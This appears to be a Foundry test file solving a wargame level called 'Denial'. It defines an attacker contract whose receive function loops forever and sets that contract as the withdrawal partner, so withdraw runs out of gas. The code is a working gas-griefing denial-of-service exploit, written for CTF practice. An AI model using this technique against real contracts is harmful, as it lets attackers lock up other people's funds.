// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {DenialFactory} from "../src/levels/DenialFactory.sol";
import {Denial} from "../src/levels/Denial.sol";

// DoS 攻击合约：receive 无限循环烧光 partner.call 转来的全部 gas
// call 无 gas 限制 → 烧掉 63/64 剩余 gas → 外层只剩 1/64，不够冷 SSTORE → 交易 OOG revert
contract DenialAttacker {
    receive() external payable {
        while (true) {}
    }
}

// Level 20: Denial
// partner.call 忽略返回值但无 gas 限制 → 用无限循环把 gas 烧到外层无法完成 transfer+SSTORE
contract Level20_Denial_Test is Test {
    address public player = makeAddr("player");
    DenialFactory public factory;
    Denial public instance;

    function setUp() public {
        factory = new DenialFactory();
        instance = Denial(payable(factory.createInstance{value: 0.001 ether}(player)));
    }

    function test_Solve() public {
        DenialAttacker attacker = new DenialAttacker();

        // 把自己设成 withdrawal partner（该函数无访问控制）
        vm.prank(player);
        instance.setWithdrawPartner(address(attacker));
        assertEq(instance.partner(), address(attacker), "partner not set");

        // 验证：withdraw 必须 revert（owner 永远收不到钱）
        // 攻击效果依赖交易 gas limit：call 烧掉 63/64，外层只剩 1/64。
        // 固定 100 万 gas（与 validateInstance 判定一致）：剩 ~15K < 冷 SSTORE 22K → OOG
        vm.expectRevert();
        instance.withdraw{gas: 1_000_000}();

        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 20 not cleared"
        );
    }
}
